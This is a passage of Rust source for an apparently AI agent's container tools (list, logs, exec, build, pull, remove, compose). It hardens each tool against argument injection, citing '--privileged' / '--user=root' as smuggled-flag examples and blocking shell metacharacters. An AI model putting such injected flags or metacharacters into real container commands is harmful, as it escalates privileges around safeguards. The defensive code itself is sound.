            "container_list",
            "filter",
            args.get("filter").and_then(|v| v.as_str()),
        )?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("container_list", "container_list")?;
        }
        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        let all = args.get("all").and_then(|v| v.as_bool()).unwrap_or(false);

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args(["ps", "--format", "{{.ID}}\t{{.Image}}\t{{.Command}}\t{{.CreatedAt}}\t{{.Status}}\t{{.Ports}}\t{{.Names}}"]);

        if all {
            cmd.arg("-a");
        }

        if let Some(filter) = args.get("filter").and_then(|v| v.as_str()) {
            cmd.args(["--filter", filter]);
        }

        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to list containers",
        )
        .await?;

        let stdout = String::from_utf8_lossy(&output.stdout).into_owned();
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);

        let containers: Vec<ContainerInfo> = stdout
            .lines()
            .filter(|line| !line.is_empty())
            .filter_map(|line| {
                let parts: Vec<&str> = line.split('\t').collect();
                // The template has 7 fields, but the Command field (index 2)
                // may itself contain tabs, producing more than 7 parts.  Merge
                // any extra parts back into the command field so we don't drop
                // valid rows.
                if parts.len() < 7 {
                    // Not enough fields for even the minimum — skip genuinely
                    // malformed lines, but don't drop rows just because the
                    // command contained tab characters.
                    return None;
                }
                let (command, names_idx) = if parts.len() > 7 {
                    // Extra tabs were in the command; rejoin parts[2..len-4]
                    let cmd = parts[2..parts.len() - 4].join("\t");
                    (cmd, parts.len() - 1)
                } else {
                    (parts[2].to_string(), 6)
                };
                Some(ContainerInfo {
                    id: parts[0].to_string(),
                    image: parts[1].to_string(),
                    command,
                    created: parts[names_idx - 3].to_string(),
                    status: parts[names_idx - 2].to_string(),
                    ports: parts[names_idx - 1].to_string(),
                    names: parts[names_idx].to_string(),
                })
            })
            .collect();

        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            8_192,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "containers": containers,
            "count": containers.len(),
            "show_all": all,
            "truncated": output.stdout_truncated || stderr_meta.truncated,
            "stdout_truncated": output.stdout_truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": output.stdout_total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": output.stdout_omitted_bytes(),
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "stderr": if stderr.is_empty() && !stderr_meta.truncated { None } else { Some(stderr_meta.text) }
        }))
    }
}

// ============================================================================
// Container Logs
// ============================================================================

/// Get container logs
pub struct ContainerLogs;

#[async_trait]
impl Tool for ContainerLogs {
    fn name(&self) -> &str {
        "container_logs"
    }

    fn description(&self) -> &str {
        "Get logs from a container"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "container": {
                    "type": "string",
                    "description": "Container ID or name"
                },
                "tail": {
                    "type": "integer",
                    "description": "Number of lines to show from end (default: 100)"
                },
                "since": {
                    "type": "string",
                    "description": "Show logs since timestamp (e.g., '2023-01-01', '10m', '1h')"
                },
                "timestamps": {
                    "type": "boolean",
                    "description": "Show timestamps (default: false)"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            },
            "required": ["container"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ContainerLogs {
    async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let container = args
            .get("container")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("container is required"))?;
        reject_flag_like_operand("container_logs", "container", Some(container))?;
        reject_flag_like_operand(
            "container_logs",
            "since",
            args.get("since").and_then(|v| v.as_str()),
        )?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("container_logs", container)?;
        }
        ensure_session_owns_container(registry, container, "container_logs")?;

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        let tail = args.get("tail").and_then(|v| v.as_u64()).unwrap_or(100);

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args(["logs", "--tail", &tail.to_string()]);

        if let Some(since) = args.get("since").and_then(|v| v.as_str()) {
            cmd.args(["--since", since]);
        }

        if args
            .get("timestamps")
            .and_then(|v| v.as_bool())
            .unwrap_or(false)
        {
            cmd.arg("-t");
        }

        cmd.arg(container);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to get container logs",
        )
        .await?;

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);

        // Container logs often go to stderr
        let logs = if stdout.is_empty() && !stderr.is_empty() {
            stderr.clone()
        } else if stderr.is_empty() {
            stdout.clone()
        } else {
            format!("{}\n{}", stdout, stderr)
        };
        let total_stream_bytes = output
            .stdout_total_bytes
            .saturating_add(output.stderr_total_bytes);
        let logs_meta = truncate_redacted_stream_meta(
            &logs,
            32_768,
            total_stream_bytes,
            output.any_stream_truncated(),
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "container": container,
            "logs": logs_meta.text,
            "lines": logs.lines().count(),
            "truncated": logs_meta.truncated,
            "stdout_truncated": output.stdout_truncated,
            "stderr_truncated": output.stderr_truncated,
            "total_bytes": logs_meta.total_bytes,
            "omitted_bytes": logs_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Container Exec
// ============================================================================

/// Execute a command in a running container
pub struct ContainerExec;

#[async_trait]
impl Tool for ContainerExec {
    fn name(&self) -> &str {
        "container_exec"
    }

    fn description(&self) -> &str {
        "Execute a command inside a running container"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "container": {
                    "type": "string",
                    "description": "Container ID or name"
                },
                "command": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Command and arguments to execute (e.g., ['ls', '-la'])"
                },
                "workdir": {
                    "type": "string",
                    "description": "Working directory inside container"
                },
                "env": {
                    "type": "object",
                    "description": "Environment variables for the command"
                },
                "user": {
                    "type": "string",
                    "description": "User to run command as (e.g., 'root', '1000:1000')"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            },
            "required": ["container", "command"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ContainerExec {
    async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let container = args
            .get("container")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("container is required"))?;
        // `--privileged` / `--user=root` here would be parsed as exec flags.
        reject_flag_like_operand("container_exec", "container", Some(container))?;
        reject_flag_like_operand(
            "container_exec",
            "workdir",
            args.get("workdir").and_then(|v| v.as_str()),
        )?;
        reject_flag_like_operand(
            "container_exec",
            "user",
            args.get("user").and_then(|v| v.as_str()),
        )?;

        let command: Vec<String> = args
            .get("command")
            .and_then(|v| v.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|v| v.as_str().map(String::from))
                    .collect()
            })
            .ok_or_else(|| anyhow::anyhow!("command is required"))?;

        if command.is_empty() {
            return Err(anyhow::anyhow!("command cannot be empty"));
        }

        const FORBIDDEN_CHARS: &[char] = &[';', '&', '|', '`', '$', '(', ')', '<', '>'];
        for arg in &command {
            if arg.chars().any(|c| FORBIDDEN_CHARS.contains(&c)) {
                anyhow::bail!("Blocked forbidden metacharacter in container command argument.");
            }
        }

        if let Some(env) = args.get("env").and_then(|v| v.as_object()) {
            for (key, val) in env {
                if let Some(v) = val.as_str() {
                    validate_container_kv("env var", key, v)?;
                }
            }
        }

        reject_private_discovery_in_container_args("container_exec", &args)?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("container_exec", container)?;
        }
        ensure_session_owns_container(registry, container, "container_exec")?;

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            verify_offline_container_network_none(runtime, container).await?;
        }

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.arg("exec");

        // Working directory
        if let Some(workdir) = args.get("workdir").and_then(|v| v.as_str()) {
            cmd.args(["-w", workdir]);
        }

        // User
        if let Some(user) = args.get("user").and_then(|v| v.as_str()) {
            cmd.args(["-u", user]);
        }

        // Environment variables
        if let Some(env) = args.get("env").and_then(|v| v.as_object()) {
            for (key, val) in env {
                if let Some(v) = val.as_str() {
                    cmd.args(["-e", &format!("{}={}", key, v)]);
                }
            }
        }

        cmd.arg(container);
        cmd.args(&command);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to exec in container",
        )
        .await?;

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stdout_meta = truncate_redacted_stream_meta(
            &stdout,
            32_768,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "container": container,
            "command": command.join(" "),
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Container Build
// ============================================================================

/// Build a container image from Dockerfile
pub struct ContainerBuild;

#[async_trait]
impl Tool for ContainerBuild {
    fn name(&self) -> &str {
        "container_build"
    }

    fn description(&self) -> &str {
        "Build a container image from a Dockerfile"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "tag": {
                    "type": "string",
                    "description": "Image tag (e.g., 'myapp:latest', 'myregistry/myapp:v1.0')"
                },
                "path": {
                    "type": "string",
                    "description": "Build context path (default: current directory)"
                },
                "dockerfile": {
                    "type": "string",
                    "description": "Path to Dockerfile (default: Dockerfile in context)"
                },
                "build_args": {
                    "type": "object",
                    "description": "Build arguments (e.g., {\"NODE_VERSION\": \"18\"})"
                },
                "no_cache": {
                    "type": "boolean",
                    "description": "Do not use cache (default: false)"
                },
                "target": {
                    "type": "string",
                    "description": "Build target stage (for multi-stage builds)"
                },
                "network": {
                    "type": "string",
                    "description": "Network mode for RUN instructions during build (forced to 'none' in --offline mode)"
                },
                "pull": {
                    "type": "boolean",
                    "description": "Attempt to pull newer base image versions (forced to false in --offline mode)"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            },
            "required": ["tag"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let tag = args
            .get("tag")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("tag is required"))?;
        reject_flag_like_operand("container_build", "tag", Some(tag))?;
        reject_flag_like_operand(
            "container_build",
            "target",
            args.get("target").and_then(|v| v.as_str()),
        )?;
        reject_flag_like_operand(
            "container_build",
            "network",
            args.get("network").and_then(|v| v.as_str()),
        )?;
        let offline_mode = crate::boot::offline_fallback::is_process_offline_mode();
        if offline_mode {
            enforce_offline_container_daemon_env("container_build", tag)?;
            validate_offline_container_pull_and_network_args("container_build", &args, true)?;
        }

        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");
        validate_container_path("container_build", "path", path)?;
        let explicit_dockerfile = args.get("dockerfile").and_then(|v| v.as_str());
        if let Some(dockerfile) = explicit_dockerfile {
            validate_container_path("container_build", "dockerfile", dockerfile)?;
        }
        if let Some(build_args) = args.get("build_args").and_then(|v| v.as_object()) {
            for (key, val) in build_args {
                if let Some(v) = val.as_str() {
                    validate_container_kv("build arg", key, v)?;
                }
            }
        }

        // Stage a filtered build context containing only regular single-link
        // files (`nlink == 1`), omitting private discovery and denied paths.
        let (staged_ctx, staged_dockerfile) =
            stage_filtered_build_context(path, explicit_dockerfile)?;
        let mut offline_required_base_images: Vec<String> = Vec::new();
        let mut offline_pinned_default_df: Option<std::path::PathBuf> = None;
        if offline_mode {
            let df_candidate = if let Some((_, ref p)) = staged_dockerfile {
                p.clone()
            } else {
                let primary = staged_ctx.path().join("Dockerfile");
                if primary.is_file() {
                    primary
                } else {
                    let lower = staged_ctx.path().join("dockerfile");
                    if lower.is_file() {
                        offline_pinned_default_df = Some(lower.clone());
                        lower
                    } else {
                        primary
                    }
                }
            };
            if !df_candidate.is_file() {
                return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                    "container_build",
                    explicit_dockerfile.unwrap_or("Dockerfile"),
                    "container_build refused in --offline mode because Dockerfile is missing or unreadable (cannot verify local FROM base images)",
                ));
            }
            let df_text = crate::tools::file::read_to_string_capped(&df_candidate, 1024 * 1024)?;
            validate_offline_dockerfile_no_remote_add(&df_text)?;
            offline_required_base_images = extract_offline_dockerfile_external_base_images(
                &df_text,
                args.get("build_args").and_then(|v| v.as_object()),
            )?;
        }

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        if offline_mode {
            for image_ref in &offline_required_base_images {
                verify_offline_local_image_exists(runtime, image_ref).await?;
            }
        }

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args(["build", "-t", tag]);
        if offline_mode {
            cmd.args(OFFLINE_CONTAINER_BUILD_FLAGS);
        } else {
            if let Some(net) = args.get("network").and_then(|v| v.as_str()) {
                cmd.args(["--network", net]);
            }
            if let Some(pull) = args.get("pull").and_then(|v| v.as_bool()) {
                cmd.arg(if pull { "--pull=true" } else { "--pull=false" });
            }
        }
        // Attribution only. Deliberately NOT the `selfware.task` key: image
        // labels are inherited by every container run from the image, and a
        // user's own container must never look selfware-owned to the reaper.
        cmd.args(crate::resources::context::image_label_args());

        // Dockerfile path (staged outside the raw workspace context)
        if let Some((_, ref df_path)) = staged_dockerfile {
            cmd.arg("-f").arg(df_path);
        } else if let Some(ref df_path) = offline_pinned_default_df {
            cmd.arg("-f").arg(df_path);
        }

        // Build args
        if let Some(build_args) = args.get("build_args").and_then(|v| v.as_object()) {
            for (key, val) in build_args {
                if let Some(v) = val.as_str() {
                    cmd.args(["--build-arg", &format!("{}={}", key, v)]);
                }
            }
        }

        // No cache
        if args
            .get("no_cache")
            .and_then(|v| v.as_bool())
            .unwrap_or(false)
        {
            cmd.arg("--no-cache");
        }

        // Target stage
        if let Some(target) = args.get("target").and_then(|v| v.as_str()) {
            cmd.args(["--target", target]);
        }

        cmd.arg(staged_ctx.path());
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_command_bounded(
            cmd,
            std::time::Duration::from_secs(600), // 10 minute timeout for builds
            MAX_CONTAINER_CMD_OUTPUT_BYTES,
        )
        .await
        .map_err(|e| match e {
            CommandRunError::Timeout(_) => anyhow::anyhow!("Build timed out"),
            other => anyhow::Error::new(other).context("Failed to build image"),
        })?;

        let raw_stdout = String::from_utf8_lossy(&output.stdout);
        let raw_stderr = String::from_utf8_lossy(&output.stderr);
        // Parse build output for image ID
        let image_id = parse_build_output(&raw_stdout, &raw_stderr);
        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stdout_meta = truncate_redacted_stream_meta(
            &stdout,
            32_768,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "tag": tag,
            "image_id": image_id,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Container Images
// ============================================================================

/// List container images
pub struct ContainerImages;

#[derive(Debug, Serialize, Deserialize)]
struct ImageInfo {
    id: String,
    repository: String,
    tag: String,
    created: String,
    size: String,
}

#[async_trait]
impl Tool for ContainerImages {
    fn name(&self) -> &str {
        "container_images"
    }

    fn description(&self) -> &str {
        "List container images"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "filter": {
                    "type": "string",
                    "description": "Filter images (e.g., 'reference=nginx*')"
                },
                "all": {
                    "type": "boolean",
                    "description": "Show all images including intermediate (default: false)"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        reject_flag_like_operand(
            "container_images",
            "filter",
            args.get("filter").and_then(|v| v.as_str()),
        )?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("container_images", "container_images")?;
        }
        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        let all = args.get("all").and_then(|v| v.as_bool()).unwrap_or(false);

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args([
            "images",
            "--format",
            "{{.ID}}\t{{.Repository}}\t{{.Tag}}\t{{.CreatedAt}}\t{{.Size}}",
        ]);

        if all {
            cmd.arg("-a");
        }

        if let Some(filter) = args.get("filter").and_then(|v| v.as_str()) {
            cmd.args(["--filter", filter]);
        }

        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to list images",
        )
        .await?;

        let stdout = String::from_utf8_lossy(&output.stdout).into_owned();
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);

        let images: Vec<ImageInfo> = stdout
            .lines()
            .filter(|line| !line.is_empty())
            .filter_map(|line| {
                let parts: Vec<&str> = line.split('\t').collect();
                if parts.len() >= 5 {
                    Some(ImageInfo {
                        id: parts[0].to_string(),
                        repository: parts[1].to_string(),
                        tag: parts[2].to_string(),
                        created: parts[3].to_string(),
                        size: parts[4].to_string(),
                    })
                } else {
                    None
                }
            })
            .collect();

        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            8_192,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "images": images,
            "count": images.len(),
            "truncated": output.stdout_truncated || stderr_meta.truncated,
            "stdout_truncated": output.stdout_truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": output.stdout_total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": output.stdout_omitted_bytes(),
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "stderr": if stderr.is_empty() && !stderr_meta.truncated { None } else { Some(stderr_meta.text) }
        }))
    }
}

// ============================================================================
// Container Pull
// ============================================================================

/// Pull a container image
pub struct ContainerPull;

#[async_trait]
impl Tool for ContainerPull {
    fn name(&self) -> &str {
        "container_pull"
    }

    fn description(&self) -> &str {
        "Pull a container image from a registry"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "image": {
                    "type": "string",
                    "description": "Image to pull (e.g., 'nginx:latest', 'python:3.11-slim')"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            },
            "required": ["image"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let image = args
            .get("image")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("image is required"))?;
        reject_flag_like_operand("container_pull", "image", Some(image))?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                "container_pull",
                image,
                "remote container registry image pulls are disabled in `--offline` mode",
            ));
        }

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args(["pull", image]);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_command_bounded(
            cmd,
            std::time::Duration::from_secs(300), // 5 minute timeout for pulls
            MAX_CONTAINER_CMD_OUTPUT_BYTES,
        )
        .await
        .map_err(|e| match e {
            CommandRunError::Timeout(_) => anyhow::anyhow!("Pull timed out"),
            other => anyhow::Error::new(other).context("Failed to pull image"),
        })?;

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stdout_meta = truncate_redacted_stream_meta(
            &stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "image": image,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Container Remove
// ============================================================================

/// Remove a container
pub struct ContainerRemove;

#[async_trait]
impl Tool for ContainerRemove {
    fn name(&self) -> &str {
        "container_remove"
    }

    fn description(&self) -> &str {
        "Remove a stopped container (use force to remove running containers)"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "container": {
                    "type": "string",
                    "description": "Container ID or name"
                },
                "force": {
                    "type": "boolean",
                    "description": "Force remove even if running (default: false)"
                },
                "volumes": {
                    "type": "boolean",
                    "description": "Remove associated volumes (default: false)"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            },
            "required": ["container"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ContainerRemove {
    async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let container = args
            .get("container")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("container is required"))?;
        reject_flag_like_operand("container_remove", "container", Some(container))?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("container_remove", container)?;
        }
        let resource_id = ensure_session_owns_container(registry, container, "container_remove")?;

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args(["rm"]);

        if args.get("force").and_then(|v| v.as_bool()).unwrap_or(false) {
            cmd.arg("-f");
        }

        if args
            .get("volumes")
            .and_then(|v| v.as_bool())
            .unwrap_or(false)
        {
            cmd.arg("-v");
        }

        cmd.arg(container);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to remove container",
        )
        .await?;

        if output.status.success() {
            registry.release_where("container_remove succeeded", |r| r.id == resource_id);
        }

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            8_192,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "container": container,
            "removed": output.status.success(),
            "stdout": stdout.trim(),
            "stderr": stderr_meta.text,
            "truncated": output.stdout_truncated || stderr_meta.truncated,
            "stdout_truncated": output.stdout_truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": output.stdout_total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": output.stdout_omitted_bytes(),
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Docker Compose / Podman Compose
// ============================================================================

/// Absolute compose project directory for the registry.
fn compose_project_dir(path: &str) -> std::path::PathBuf {
    let dir = std::path::PathBuf::from(crate::tools::workspace_root::anchor(path));
    let dir = if dir.is_absolute() {
        dir
    } else {
        crate::tools::workspace_root::current_path().join(dir)
    };
    std::fs::canonicalize(&dir).unwrap_or(dir)
}

/// Run docker-compose or podman-compose commands
pub struct ComposeUp;

#[async_trait]
impl Tool for ComposeUp {
    fn name(&self) -> &str {
        "compose_up"
    }

    fn description(&self) -> &str {
        "Start services defined in docker-compose.yml (docker compose up / podman-compose up)"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "path": {
                    "type": "string",
                    "description": "Path to directory containing docker-compose.yml (default: current directory)"
                },
                "file": {
                    "type": "string",
                    "description": "Compose file name (default: docker-compose.yml)"
                },
                "services": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Specific services to start (default: all)"
                },
                "detach": {
                    "type": "boolean",
                    "description": "Run in background (default: true)"
                },
                "build": {
                    "type": "boolean",
                    "description": "Build images before starting (default: false)"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ComposeUp {
    pub(crate) async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");
        validate_container_path("compose_up", "path", path)?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                "compose_up",
                path,
                "compose_up creates bridged networks and may pull remote images; use `container_run` with `network: \"none\"` in `--offline` mode",
            ));
        }
        if let Some(file) = args.get("file").and_then(|v| v.as_str()) {
            // `-f` resolves against the compose project directory (`path`).
            let file_in_project = std::path::Path::new(&crate::tools::workspace_root::anchor(path))
                .join(file)
                .to_string_lossy()
                .into_owned();
            reject_flag_like_operand("compose_up", "file", Some(file))?;
            validate_container_path("compose_up", "file", &file_in_project)?;
        }
        // Service names are positional operands after `up`: `--no-deps`-style
        // or `--project-directory=/elsewhere` items would become flags.
        if let Some(services) = args.get("services").and_then(|v| v.as_array()) {
            reject_flag_like_operands(
                "compose_up",
                "services",
                services.iter().filter_map(|v| v.as_str()),
            )?;
        }

        let explicit_file = args.get("file").and_then(|v| v.as_str());
        let anchored_project = std::path::PathBuf::from(crate::tools::workspace_root::anchor(path));
        let workspace = crate::tools::workspace_root::current_path();
        let validated = super::validation::validate_compose_project(
            &anchored_project,
            explicit_file,
            &workspace,
        )?;

        // Build read-only mask + staged build context override YAML so:
        // 1) any host bind mount (service volume or top-level driver_opts.device)
        //    has private discovery / credential children masked `:ro`, and
        // 2) every compose `build:` context is staged into a filtered temp
        //    directory (`nlink == 1`, private discovery and denied paths omitted)
        //    instead of sending the raw project directory to the daemon.
        let _compose_mask_guard = tempfile::tempdir().context("create compose mask directory")?;
        let mut _staged_build_guards: Vec<tempfile::TempDir> = Vec::new();
